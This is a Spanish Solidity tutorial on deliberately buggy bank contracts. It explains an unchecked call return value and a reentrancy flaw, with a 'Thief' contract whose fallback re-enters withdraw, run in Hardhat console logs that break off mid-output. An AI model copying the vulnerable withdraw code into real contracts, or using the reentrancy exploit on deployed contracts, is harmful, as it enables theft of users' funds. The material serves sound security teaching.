# Un ejemplo de contrato bancario con errores

## El contrato `BuggyBank`

El contrato `BuggyBank` modela un banco en el que es posible depositar, retirar y transferir fondos. Es similar al contrato `Bank` del ejemplo [Bank](../Bank/README.md), pero tiene algunos errores de programación que permiten que los clientes roben fondos del banco. Detallaremos las diferencias con el otro contrato.

### Versión del compilador

En este caso utilizamos una versión anterior del compilador, la 0.5.16. Usamos esta versión porque con el correr del tiempo se han agregado características que protegen contra algunos de los errores que mostraremos en este ejemplo (aunque no todos).

Aprovecharemos la oportunidad para mostrar algunas diferencias entre los distintos compiladores.

### Constructor

El constructor es similar al del contrato `Bank` del ejemplo [Bank](../Bank/README.md), con la diferencia que requiere el modificador `public`, que no es necesario en las versiones actuales.

```solidity
    constructor() public {
        manager = msg.sender;
        emit ContractCreated(manager);
    }
```

### Retiro de fondos

En este contrato, la función `withdraw` tiene serios problemas.

```solidity
function withdraw(uint amount) public enoughFunds(amount) {
    accounts[msg.sender].balance -= amount;
    msg.sender.call.value(amount)("");
    emit Withdraw(msg.sender, amount);
}
```

Como podemos ver, no utiliza la función `transfer`, sino la función `call` del tipo `address`. La función `call` es una función miembro de `address` que permite invocar una función de un contrato. La función `call` recibe como argumento un `bytes` que representa la llamada a la función a invocar. En este caso le pasamos una cadana vacía, por lo cual no estamos invocando ninguna función específica. Lo que estamos haciendo es invocar la función `fallback` del contrato, que es una función especial que se invoca cuando no se especifica una función a invocar. La función `fallback` no recibe argumentos y no tiene valor de retorno. En este caso, la función `fallback` simplemente recibe los fondos transferidos.

Podemos ver que el valor de la transferencia se expresa con la notación `call.value(amount)("")`. En esto también difiere del mecanismo actual, en el cual se utiliza la notación `call{value: amount}("")`.

La función `call` devuelve un valor booleano que indica si la invocación fue exitosa o no, y un valor de tipo `bytes` con los datos devueltos por la función invocada. En este caso, no verificamos el valor de retorno de la función `call`, por lo cual no podemos saber si la invocación fue exitosa o no. Esto es un error de programación, ya que si la invocación falla, el cliente perderá los fondos que transfirió al contrato.

El otro problema vinculado con el uso de `call` es que no sabemos si el destinatario de los fondos es una cuenta externa o un contrato. En el caso de que se trate de un contrato, la invocación de la función `fallback` puede fallar, y el cliente perderá los fondos que transfirió al contrato. Por otro lado, tampoco sabemos si la función `fallback` del contrato destinatario tiene algún efecto secundario que pueda afectar al contrato `BuggyBank`.

Una versión más segura de la función `withdraw` sería la siguiente:

```solidity
function withdraw(uint amount) public enoughFunds(amount) {
    accounts[msg.sender].balance -= amount;
    (bool ok,) = msg.sender.call.value(amount)("");
    require(ok, "Transfer failed.");
    emit Withdraw(msg.sender, amount);
}
```

En este caso, verificamos el valor de retorno de la función `call`, y en caso de que la invocación falle, lanzamos una excepción con la función `require`. De esta forma, el cliente no perderá los fondos que transfirió al contrato.

Sin embargo, seguimos teniendo el problema de los potenciales efectos secundarios de la función `fallback` del contrato de destino. Para resolver este problema, podemos utilizar la función `transfer`, que es una función miembro de `address` que permite transferir fondos a una cuenta externa o a un contrato. La función `transfer` es similar a la función `call`, pero no devuelve ningún valor, y en caso de que la invocación falle, lanza una excepción. Además, a diferencia de `call`, la función `transfer` limita la cantidad de gas que se puede gastar en la invocación de la función `fallback` del contrato de destino. Esto evita que el contrato de destino pueda ejecutar código arbitrario en el contexto del contrato `BuggyBank`.

La función `send` también es una función miembro de `address` que permite transferir fondos a una cuenta externa o a un contrato. La función `send` es similar a la función `transfer`, pero no lanza una excepción en caso de que la invocación falle. En cambio, devuelve un valor booleano que indica si la invocación fue exitosa o no.

### Terminación del contrato

La función `kill` permite terminar el contrato. Tiene el modificador `onlyManager`, que indica que la función solo puede ser invocada por el administrador del contrato.

```solidity
function kill() public onlyManager {
    emit ContractTerminated(manager, address(this).balance);
    selfdestruct(msg.sender);
}
```

La función emite el evento `ContractTerminated` y luego invoca la función `selfdestruct`, que transfiere todos los fondos del contrato a la dirección especificada como argumento (en este caso el administrador), y finaliza el contrato.

**`selfdestruct` ha sido declarada obsoleta (*deprecated*)** y su uso no es recomendable. Está como demostración de un tipo de función que solo puede ser invocada por el administrador del contrato.

## Interacción con el contrato `BuggyBank`

Veamos un ejemplo de interacción con el contrato `BuggyBank` desde la consola de `hardhat`. Podríamos desplegar los contratos con `ignition`, pero los desplegaremos desde adentro de la consola (sólo como ejemplo, no porque el comportamiento de los contratos sea diferente).

```javascript
> const accounts = await ethers.getSigners()
undefined
> const BuggyBank = await ethers.getContractFactory("BuggyBank")
undefined
> let buggyBank = await BuggyBank.deploy()
undefined
> buggyBankAddress = await buggyBank.getAddress()
'0x5FbDB2315678afecb367f032d93F642f64180aa3'
```

Depositamos 100.000 wei desde accounts[0]:

```javascript
> await buggyBank.connect(accounts[0]).deposit({ value: 100_000n })
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 2,
  blockHash: '0x42b540a1bc882697c7a84c5a7fd085464e37cb6c151b770582a425c65d1a383c',
  index: undefined,
  hash: '0x77ecaad7d2e75553aa424b615206bea902da9dc1b6c8c6b24f1d3376caacdd8e',
  type: 2,
  to: '0x5FbDB2315678afecb367f032d93F642f64180aa3',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 1,
  gasLimit: 30000000n,
  gasPrice: 975012619n,
  maxPriorityFeePerGas: 232421875n,
  maxFeePerGas: 975012619n,
  maxFeePerBlobGas: null,
  data: '0xd0e30db0',
  value: 100000n,
  chainId: 31337n,
  signature: Signature { r: "0x0514d7d99736a7e078088cc0048aec24ff819278447a8aa15b9437f8fb0144d1", s: "0x4c2fffe07b7df9f9b1967cfb46d2b7f9b17bdd7c7d0d116a748e5b02dd9bd7da", yParity: 0, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
```

Vemos que el balance de `buggyBank` es 100.000 wei:

```javascript
> await ethers.provider.getBalance(buggyBankAddress)
100000n
```

Vemos que para `buggyBank`, el balance de `accounts[0]` es 100.000 wei:

```javascript
> await buggyBank.balance(accounts[0])
100000n
```

Retiramos 40.000 wei desde `accounts[0]`:

```javascript
> await buggyBank.connect(accounts[0]).withdraw(40_000n)
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 3,
  blockHash: '0x4d2659797307b690a7358608f7891a69100904590a2cd63a860cd1bb2e8ed736',
  index: undefined,
  hash: '0x98f5c227e6b9df61f6bd3d0b4e425d4552d59de3b22dfd6b7517da69236c88ac',
  type: 2,
  to: '0x5FbDB2315678afecb367f032d93F642f64180aa3',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 2,
  gasLimit: 30000000n,
  gasPrice: 853680400n,
  maxPriorityFeePerGas: 204632278n,
  maxFeePerGas: 853680400n,
  maxFeePerBlobGas: null,
  data: '0x2e1a7d4d0000000000000000000000000000000000000000000000000000000000009c40',
  value: 0n,
  chainId: 31337n,
  signature: Signature { r: "0x0784eb6b8a4b0213d39baf6c1bbdaa17ac8ab409e282055bcea17f2e79522857", s: "0x4ad9cd71b7c6d1f06746e62522130643c55b150ef6b92e57cc3396a89a9258a7", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
```

Vemos que el balance de `accounts[0]` es 60.000 wei:

```javascript
> await buggyBank.balance(accounts[0])
60000n
```

El código no produce problemas cuando interactúa con una cuenta externa. Sin embargo, veamos que ocurre cuando interactúa con otro contrato.

Para ello utilizaremos una versión modificada del contrato `Client`, en el cual el método `fallback` falla si el monto a retirar no es mayor que 1.000 wei:

```javascript
function() external payable {
    emit ClientTransferReceived(msg.sender, msg.value);
    require(msg.value > 1000, "amount is too low");
}
```

Vemos aquí otra diferencia de entre versiones de Solidity. En esta versión, no se define una función `receive`, sino que se define una función `payable` sin nombre. Esta función es la que se ejecuta cuando se realiza una transferencia de fondos a un contrato.

Probemos la interacción entre `bank` y `client`:

```javascript
> const Client = await ethers.getContractFactory("Client")
undefined
> let client = await Client.deploy()
undefined
> clientAddress = await client.getAddress()
'0xCf7Ed3AccA5a467e9e704C703E8D87F634fB0Fc9'
> await client.connect(accounts[0]).deposit(buggyBankAddress, {value: 100_000n})
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 5,
  blockHash: '0xe3174edb71b7a77b35067f76843f4c27aecd3866a34b4dcade784f03083984ba',
  index: undefined,
  hash: '0x6c401c4b080d873a77d03dda5713e0adf055f6c5cdf2ede52e43dcfacdb19332',
  type: 2,
  to: '0xCf7Ed3AccA5a467e9e704C703E8D87F634fB0Fc9',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 4,
  gasLimit: 30000000n,
  gasPrice: 657388629n,
  maxPriorityFeePerGas: 156823913n,
  maxFeePerGas: 657388629n,
  maxFeePerBlobGas: null,
  data: '0xf340fa010000000000000000000000005fbdb2315678afecb367f032d93f642f64180aa3',
  value: 100000n,
  chainId: 31337n,
  signature: Signature { r: "0x20013c70d944677bdaca62078d541870c4c6d19b3835fce8a6a33bfb3ef69ba1", s: "0x00ec35c263e7e1103aa8293762e947ea892d96669b66514083dd31f978747dfa", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
```

El depósito se realizó correctamente. Ahora intentemos retirar fondos:

```javascript
> await client.connect(accounts[0]).withdraw(buggyBankAddress, 10_000n)
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 6,
  blockHash: '0x85d420e3ce5f40049a0d982fbfa21cb603060fdf7c524b111c9aa647e63778b1',
  index: undefined,
  hash: '0xfd8f8d29e5905e3ba87b8f4736199216bb2d63c5cc521b92c4ad39bfdfa06437',
  type: 2,
  to: '0xCf7Ed3AccA5a467e9e704C703E8D87F634fB0Fc9',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 5,
  gasLimit: 30000000n,
  gasPrice: 575645164n,
  maxPriorityFeePerGas: 137970453n,
  maxFeePerGas: 575645164n,
  maxFeePerBlobGas: null,
  data: '0xf3fef3a30000000000000000000000005fbdb2315678afecb367f032d93f642f64180aa30000000000000000000000000000000000000000000000000000000000002710',
  value: 0n,
  chainId: 31337n,
  signature: Signature { r: "0xda15034077392cee6f69f03a972d4edc6408a324788962b543ad28f6726ab488", s: "0x4b0df5489c158c6540eb6f4ac63dcabeda81d1a5bb2bb00cc1f3f3c7704620b3", yParity: 0, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
> await buggyBank.balance(clientAddress)
90000n
> await ethers.provider.getBalance(clientAddress)
10000n
```

La extracción funcionó correctamente. Ahora probemos retirar 1.000 wei:

```javascript
> await client.connect(accounts[0]).withdraw(buggyBankAddress, 1_000n)
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 7,
  blockHash: '0xa25fa653744ed2c67bfbca7260baf67be158e58c5019a05702e1df189f42279c',
  index: undefined,
  hash: '0xece50b8ab1eba4f58bd1c4bf59e06669ca0eae6cde381e1b11cefe158144461b',
  type: 2,
  to: '0xCf7Ed3AccA5a467e9e704C703E8D87F634fB0Fc9',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 6,
  gasLimit: 30000000n,
  gasPrice: 503898535n,
  maxPriorityFeePerGas: 120814417n,
  maxFeePerGas: 503898535n,
  maxFeePerBlobGas: null,
  data: '0xf3fef3a30000000000000000000000005fbdb2315678afecb367f032d93f642f64180aa300000000000000000000000000000000000000000000000000000000000003e8',
  value: 0n,
  chainId: 31337n,
  signature: Signature { r: "0x746128c57767973a26cfe8b247ecc446f4fdcc98d0c7e32cfc4a7de74459ae44", s: "0x15ed7473e4b475a890be5b2e9ea4cf4ab8bbcf482307b2fe1a40e38f337c074a", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
```

Parece que todo funcionó bien. Veamos el saldo del cliente:

```javascript
> await buggyBank.balance(clientAddress)
89000n
> await ethers.provider.getBalance(clientAddress)
10000n
```

¡Ups!. El saldo del cliente no ha cambiado, pero el saldo de la cuenta bancaria ha disminuido en 1.000 wei.

Esto se debe a que la función `fallback` falló, pero como no verificamos el valor de retorno de `call`, no se lanzó ninguna excepción. Por lo tanto el banco no se enteró de que la transacción falló y descontó el dinero de la cuenta del cliente, por más que la transferencia no se realizó.

## Un error más grave: el contrato `VeryBuggyBank`

Veamos ahora un contrato que tiene un error más grave. Este contrato es  `VeryBuggyBank`:

```solidity
import "./BuggyBank.sol";

contract VeryBuggyBank is BuggyBank{

    function withdraw(uint amount) public enoughFunds(amount) {
        msg.sender.call.value(amount)("");
        accounts[msg.sender].balance -= amount;
        emit Withdraw(msg.sender, amount);
    }
}
```

Este contrato hereda de `BuggyBank` y redefine la función `withdraw`. El código es similar, salvo que en este caso se decrementa el balance *después* de llamar a `call.value(amount)("")`.

Esto implica que si la función `fallback` del contrato de destino vuelve a llamar a `withdraw`, el control de seguridad `enoughFunds(amount)` **seguirá siendo válido**, ya que el balance todavía no fue actualizado. El atacante puede así retirar el mismo monto múltiples veces antes de que el balance sea decrementado.

Para explotar este problema utilizaremos el contrato `Thief`. Este contrato es similar a `Client`, pero el comportamiento de la función `fallback` depende de una variable global `retry`:

```solidity
    function() external payable {
        emit ThiefTransferReceived(msg.sender, msg.value);
        if (retry > 0) {
            retry -= 1;
            BuggyBank(msg.sender).withdraw(msg.value);
        }
    }
```

Si `retry` es mayor que cero, el contrato `Thief` intentará retirar más dinero de la cuenta bancaria. Si `retry` es cero, el contrato `Thief` no hará nada.

El contrato `Thief` tiene un método `steal` que permite configurar el valor de `retry`:

```solidity
function steal(address addr, uint amount, uint times) public onlyThief {
    retry = times;
    BuggyBank(addr).withdraw(amount);
    emit ThiefSteal(addr,amount,times);
}
```

Veamos la interacción entre el contrato `Thief` y el contrato `VeryBuggyBank`. Primero desplegamos ambos contratos:

```javascript
> const VeryBuggyBank = await ethers.getContractFactory("VeryBuggyBank")
undefined
> let veryBuggyBank = await VeryBuggyBank.deploy()
undefined
> veryBuggyBankAddress = await veryBuggyBank.getAddress()
'0xa513E6E4b8f2a923D98304ec87F64353C4D5C853'
> let Thief = await ethers.getContractFactory("Thief")
undefined
> let thief = await Thief.deploy()
undefined
> thiefAddress = await thief.getAddress()
'0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6'
```

A continuación, depositemos 100.000 wei en el banco desde `accounts[0]`:

```javascript
> await veryBuggyBank.connect(accounts[0]).deposit({value: 100_000n})
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 10,
  blockHash: '0x8b8fe0037c9114bbee73608f24fc331cb7a7ef9156c4ce64ed3d46abf7c9ee7c',
  index: undefined,
  hash: '0x4187bff0f218255981126d2df65ee8d18e4c47fccdf811dd40b5b353b606cded',
  type: 2,
  to: '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 9,
  gasLimit: 30000000n,
  gasPrice: 342054493n,
  maxPriorityFeePerGas: 81506522n,
  maxFeePerGas: 342054493n,
  maxFeePerBlobGas: null,
  data: '0xd0e30db0',
  value: 100000n,
  chainId: 31337n,
  signature: Signature { r: "0x1dd8b53cae643138b47d241e462039fadbbb979bc3ee777bdf6233a9f3e2601e", s: "0x5d8095659cd3488b4287377c3d49b732af62e116710c69cc9e5d95c946adfbc7", yParity: 0, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
> await veryBuggyBank.balance(accounts[0])
100000n
> await ethers.provider.getBalance(veryBuggyBankAddress)
100000n
```

Ahora el ladrón hace un depósito de 50.000 wei:

```javascript
> await thief.connect(accounts[1]).deposit(veryBuggyBankAddress, {value: 50_000n})
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 11,
  blockHash: '0xb2402634cc4d72671862c60997e59d4871a26eed4782d1ba9406b454719c13bc',
  index: undefined,
  hash: '0x8b9c05f5d53191b19870ed8783c03f0af0f878c4b369b501ef218b4be78dcf65',
  type: 2,
  to: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
  from: '0x70997970C51812dc3A010C7d01b50e0d17dc79C8',
  nonce: 0,
  gasLimit: 30000000n,
  gasPrice: 299488654n,
  maxPriorityFeePerGas: 71789214n,
  maxFeePerGas: 299488654n,
  maxFeePerBlobGas: null,
  data: '0xf340fa01000000000000000000000000a513e6e4b8f2a923d98304ec87f64353c4d5c853',
  value: 50000n,
  chainId: 31337n,
  signature: Signature { r: "0x15e5cd3cfca4defa4ac19e96505207bb2fe4c6f80e7f3d394820fb896825862a", s: "0x1ce114fbe47f379b3bc88af1e4fe736c795de4f90a8784f663b27c9446d41681", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
> await veryBuggyBank.balance(thiefAddress)
50000n
```

Hasta ahora, todo parece normal. Depositamos 100.000 wei desde `accounts[0]` y 50.000 wei desde `thief`. El balance del banco es correcto:
  
  ```javascript
> await ethers.provider.getBalance(veryBuggyBankAddress)
150000n
```

Intentemos un retiro:
  
  ```javascript
> await thief.withdraw(veryBuggyBankAddress, 10_000n)
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 13,
  blockHash: '0xf2b2986a01cd61345e1355325761109819072e6a6e7cb6f8675e440984d7d39b',
  index: undefined,
  hash: '0xcc4f4e7ae7a9e6416a2a5e78ec893e6c2c49dadf9bbc1d1fbd726976f11bb5c0',
  type: 2,
  to: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 10,
  gasLimit: 30000000n,
  gasPrice: 229520422n,
  maxPriorityFeePerGas: 55039824n,
  maxFeePerGas: 229520422n,
  maxFeePerBlobGas: null,
  data: '0xf3fef3a3000000000000000000000000a513e6e4b8f2a923d98304ec87f64353c4d5c8530000000000000000000000000000000000000000000000000000000000002710',
  value: 0n,
  chainId: 31337n,
  signature: Signature { r: "0x2a22607188566959a40a604e2216a4fe3f16ae3d5f1d1f8ee9365ff31504e061", s: "0x695f96d8329278b2d516fb5c843a6c76c7dcbde7c5e9bb1361a71f7020400567", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
> await veryBuggyBank.balance(thiefAddress)
40000n
> await ethers.provider.getBalance(thiefAddress)
10000n
```

Nuevamente, el resultado parece ser correcto. Retiramos 10.000 wei desde `thief` y el balance del banco es correcto, así como el balance de `thief`.
  
Ahora tratemos de usar la función `steal`:
  
```javascript  
> tx = await thief.steal(veryBuggyBankAddress, 30_000, 3)
ContractTransactionResponse {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  blockNumber: 20,
  blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
  index: undefined,
  hash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
  type: 2,
  to: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  nonce: 17,
  gasLimit: 30000000n,
  gasPrice: 91566013n,
  maxPriorityFeePerGas: 21953369n,
  maxFeePerGas: 91566013n,
  maxFeePerBlobGas: null,
  data: '0xafbefa4b000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c000000000000000000000000000000000000000000000000000000000000075300000000000000000000000000000000000000000000000000000000000000003',
  value: 0n,
  chainId: 31337n,
  signature: Signature { r: "0xf61cfc0c9a6a1ed6bfe49fd5c4c722add100ccaeb60f25024dab666eb68d0854", s: "0x2d148c82f9239a3ed7fa9f00b5c2e7baf6b2a0694602f10e053e9df1912b57ac", yParity: 1, networkV: null },
  accessList: [],
  blobVersionedHashes: null,
  authorizationList: null
}
> receipt = await tx.wait()
ContractTransactionReceipt {
  provider: HardhatEthersProvider {
    _hardhatProvider: LazyInitializationProviderAdapter {
      _providerFactory: [AsyncFunction (anonymous)],
      _emitter: [EventEmitter],
      _initializingPromise: [Promise],
      provider: [BackwardsCompatibilityProviderAdapter]
    },
    _networkName: 'hardhat',
    _blockListeners: [],
    _transactionHashListeners: Map(0) {},
    _eventListeners: []
  },
  to: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
  from: '0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266',
  contractAddress: null,
  hash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
  index: 0,
  blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
  blockNumber: 20,
  logsBloom: '0x00000000000000000000000000000000000000000000000000100000000000000000000000000000400000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000000000000000400000000000000000000000000000000000000000000000000000000000000004001000000000000000000000000000000000000200000400000000100000000000000000000000000000000000000000000000004000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000010000002000000000000020000000000400000000000',
  gasUsed: 79792n,
  blobGasUsed: undefined,
  cumulativeGasUsed: 79792n,
  gasPrice: 91566013n,
  blobGasPrice: undefined,
  type: 2,
  status: 1,
  root: undefined
}
> receipt.logs
[
  EventLog {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
    data: '0x000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c00000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x6b93c000385c6a4c1c4610175bc4166ff01cbabf1e401fe055ea72d58271df57'
    ],
    index: 0,
    transactionIndex: 0,
    interface: Interface {
      fragments: [Array],
      deploy: [ConstructorFragment],
      fallback: [FallbackFragment],
      receive: true
    },
    fragment: EventFragment {
      type: 'event',
      inputs: [Array],
      name: 'ThiefTransferReceived',
      anonymous: false
    },
    args: Result(2) [ '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853', 30000n ]
  },
  EventLog {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
    data: '0x000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c00000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x6b93c000385c6a4c1c4610175bc4166ff01cbabf1e401fe055ea72d58271df57'
    ],
    index: 1,
    transactionIndex: 0,
    interface: Interface {
      fragments: [Array],
      deploy: [ConstructorFragment],
      fallback: [FallbackFragment],
      receive: true
    },
    fragment: EventFragment {
      type: 'event',
      inputs: [Array],
      name: 'ThiefTransferReceived',
      anonymous: false
    },
    args: Result(2) [ '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853', 30000n ]
  },
  EventLog {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
    data: '0x000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c00000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x6b93c000385c6a4c1c4610175bc4166ff01cbabf1e401fe055ea72d58271df57'
    ],
    index: 2,
    transactionIndex: 0,
    interface: Interface {
      fragments: [Array],
      deploy: [ConstructorFragment],
      fallback: [FallbackFragment],
      receive: true
    },
    fragment: EventFragment {
      type: 'event',
      inputs: [Array],
      name: 'ThiefTransferReceived',
      anonymous: false
    },
    args: Result(2) [ '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853', 30000n ]
  },
  EventLog {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0x2279B7A0a67DB372996a5FaB50D91eAA73d2eBe6',
    data: '0x000000000000000000000000a51c1fc2f0d1a1b8494ed1fe312d7c3a78ed91c00000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x6b93c000385c6a4c1c4610175bc4166ff01cbabf1e401fe055ea72d58271df57'
    ],
    index: 3,
    transactionIndex: 0,
    interface: Interface {
      fragments: [Array],
      deploy: [ConstructorFragment],
      fallback: [FallbackFragment],
      receive: true
    },
    fragment: EventFragment {
      type: 'event',
      inputs: [Array],
      name: 'ThiefTransferReceived',
      anonymous: false
    },
    args: Result(2) [ '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853', 30000n ]
  },
  Log {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
      _blockListeners: [],
      _transactionHashListeners: Map(0) {},
      _eventListeners: []
    },
    transactionHash: '0xff7f907cfa3cd05ca006c95f5e8f26a1107fbe35ee3d2fffc67469b065dda225',
    blockHash: '0x0178cdbcc279ede655bdf18b88ae9b815a1eed670527da66058d9ed7084f6d4a',
    blockNumber: 20,
    removed: undefined,
    address: '0xa513E6E4b8f2a923D98304ec87F64353C4D5C853',
    data: '0x0000000000000000000000000dcd1bf9a1b36ce34237eeafef220932846bcd820000000000000000000000000000000000000000000000000000000000007530',
    topics: [
      '0x884edad9ce6fa2440d8a54cc123490eb96d2768479d49ff9c7366125a9424364'
    ],
    index: 4,
    transactionIndex: 0
  },
  Log {
    provider: HardhatEthersProvider {
      _hardhatProvider: [LazyInitializationProviderAdapter],
      _networkName: 'hardhat',
